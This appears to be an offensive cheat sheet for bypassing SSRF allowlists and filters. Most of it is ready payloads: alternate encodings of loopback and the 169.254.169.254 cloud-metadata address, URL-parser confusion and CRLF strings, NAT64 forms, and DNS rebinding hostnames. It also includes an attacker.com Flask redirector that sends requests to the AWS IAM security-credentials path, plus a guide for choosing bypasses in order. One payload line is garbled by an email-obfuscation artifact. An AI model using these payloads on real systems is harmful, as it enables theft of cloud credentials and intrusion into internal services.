# SSRF Filter / Allowlist Bypass

When the app rejects `localhost`, `127.0.0.1`, `169.254.169.254`, or "private IPs", the control is one of
four things. Identify which, then pick the matching bypass — don't spray blindly.

## BYPASS DECISION TREE

```
Payload rejected? Identify the control:
├── String-matches the host/IP literal      → ALTERNATE IP ENCODING + PARSER CONFUSION
├── Resolves DNS once, then connects         → DNS REBINDING (TOCTOU)
├── Validates only the first/origin host     → OPEN-REDIRECT CHAIN
└── Blocks RFC1918/link-local after resolve  → NAT64 / IPv6-mapped / decimal edge cases
```

---

## 1. ALTERNATE IP ENCODINGS

### 127.0.0.1 (localhost)
```
http://127.0.0.1/
http://127.1/                  # short form
http://0/                      # → 0.0.0.0 → localhost on many stacks
http://0.0.0.0/
http://2130706433/             # decimal
http://0x7f000001/             # hex
http://0x7f.0x0.0x0.0x1/       # dotted hex
http://0177.0.0.1/             # octal
http://0177.0000.0000.0001/    # padded octal
http://127.0.0.1.nip.io/       # wildcard DNS → 127.0.0.1
http://localtest.me/           # resolves to 127.0.0.1
http://[::1]/                  # IPv6 loopback
http://[::]/                   # IPv6 unspecified → localhost
http://[0:0:0:0:0:ffff:127.0.0.1]/   # IPv4-mapped IPv6
http://①②⑦.⓪.⓪.①/             # unicode digit homoglyphs (some parsers normalize)
```

### 169.254.169.254 (AWS/Azure/GCP metadata) — memorize these
```
http://169.254.169.254/
http://2852039166/                       # decimal
http://0xA9FEA9FE/                        # hex (full)
http://0xA9.0xFE.0xA9.0xFE/               # dotted hex
http://0250.0376.0250.0376/               # octal (169=0250, 254=0376)
http://169.254.169.254./                  # trailing dot (skips some suffix checks)
http://169.254.169.254.nip.io/            # wildcard DNS
http://[::ffff:a9fe:a9fe]/                # IPv4-mapped IPv6
http://[0:0:0:0:0:ffff:169.254.169.254]/  # IPv4-mapped IPv6, dotted tail
http://[64:ff9b::a9fe:a9fe]/              # NAT64 well-known prefix
http://[64:ff9b::169.254.169.254]/        # NAT64 dotted tail
```
GCP metadata host: `metadata.google.internal` → also `http://metadata.google.internal./` (trailing dot),
or its IP `169.254.169.254` in any encoding above.

---

## 2. PARSER CONFUSION (URL-parser vs HTTP-client disagree)

The validator parses the URL one way; the fetch client parses it another. Classic split-brain payloads:
```
http://allowed.com@169.254.169.254/          # userinfo: validator sees allowed.com, client connects to .254
http://169.254.169.254#@allowed.com/         # fragment splits host
http://169.254.169.254?@allowed.com/         # query splits host
http://allowed.com\@169.254.169.254/         # backslash (browsers/Go treat \ as /)
http://169.254.169.254\.allowed.com/         # backslash in host
http://allowed.com%2F@169.254.169.254/       # encoded slash in userinfo
http://169.254.169.254%2523.allowed.com/     # double-encoded # 
http://foo@allowed.com@169.254.169.254/      # multiple @ — last wins in many clients
http://allowed.com.169.254.169.254.nip.io/   # allowed.com as a subdomain label
http:169.254.169.254/                         # missing slashes
//169.254.169.254/                            # scheme-relative
```
CRLF/whitespace in host (also enables header/protocol injection — see protocol-smuggling.md):
```
http://169.254.169.254%0d%0aHost:allowed.com/
http://169.254.169.254%09/        # tab
http://169.254.169.254%20/        # space
http://169.254.169.254%2509/      # double-encoded tab
```

> **Real report (GitLab $347↑, hackerone.com/reports/632101):** a mitigation bypass — the allowlist was
> defeated by exactly this class of parser/encoding disagreement plus DNS rebinding.

---

## 3. OPEN-REDIRECT CHAIN (validator checks only the first host)

If the fetcher validates the supplied host but **follows redirects**, host an endpoint on an allowlisted
(or attacker) origin that 302s to internal/metadata:
```
# Your server at https://attacker.com/r responds:
HTTP/1.1 302 Found
Location: http://169.254.169.254/latest/meta-data/iam/security-credentials/

# Feed the app:
https://attacker.com/r
```
Variations:
- Chain through an **on-target open redirect** so even an allowlist-of-our-own-domains passes.
- Use `Location: http://169.254.169.254/...` for metadata, or `file:///etc/passwd` if the client honors it.
- Multi-hop: 302 → 302 → internal, to defeat "only one redirect" naive checks.
- 307/308 preserve method+body — useful when you need a POST/PUT to reach IMDSv2 token endpoint.

```python
# Quick redirector (Flask)
from flask import Flask, redirect
app = Flask(__name__)
@app.route("/r")
def r(): return redirect("http://169.254.169.254/latest/meta-data/iam/security-credentials/", code=302)
```

---

## 4. DNS REBINDING (TOCTOU — resolve passes as public, fetch hits internal)

Use when the app resolves the hostname, validates the IP as public, then **re-resolves** (or the TTL=0
record flips) at fetch time to an internal IP.

```
Setup:
  attacker.com  → returns PUBLIC ip (e.g. 1.2.3.4) on 1st query, 169.254.169.254 on 2nd
  TTL = 0  (force re-resolution between check and use)
Tools:
  - rbndr            (https://github.com/taviso/rbndr)  →  <hexA>.<hexB>.rbndr.us
  - singularity-of-origin (NCC)  — full rebinding server with web UI
  - your own auth NS that alternates A records / rotates per query
Payload:
  http://<rebinding-host>/latest/meta-data/iam/security-credentials/
```
rbndr example (alternates between 7f000001=127.0.0.1 and a9fea9fe=169.254.169.254):
```
7f000001.a9fea9fe.rbndr.us
```

> **When to choose this**: encodings fail (the host is resolved, not string-matched) AND the redirect chain
> fails (it re-validates after redirect). Rebinding beats both because validation and connection use
> different DNS answers.

---

## 5. NAT64 / IPv6 EGRESS

On IPv6-only or dual-stack egress that blocks IPv4 link-local but not its NAT64 mapping:
```
http://[64:ff9b::a9fe:a9fe]/latest/meta-data/      # 169.254.169.254 via NAT64 /96 prefix
http://[64:ff9b::169.254.169.254]/                  # dotted tail form
```
Also try the org's own NAT64 prefix if discoverable; the well-known `64:ff9b::/96` is the default.

---

## 6. SCHEME / CASE / MISC

```
HtTp://169.254.169.254/        # mixed-case scheme
http://169.254.169.254:80/     # explicit port (skips "no port" checks)
http://169.254.169.254:0/      # port 0 quirks
http://①⑥⑨...                  # unicode normalization
http://169.254.169.254%00.allowed.com/   # null byte truncation (legacy parsers)
http://[email protected]/ via gopher://  # smuggle host in protocol (see protocol-smuggling.md)
```

---

## ORDERING CHEAT (fastest to slowest to set up)

```
1. Decimal/hex/octal + [::]              (instant, no infra)
2. nip.io / trailing dot                 (instant)
3. @-confusion / backslash               (instant)
4. open-redirect via your server         (1 min infra)
5. NAT64                                  (instant, only if IPv6 egress)
6. DNS rebinding                          (most setup; use when all else fails)
```
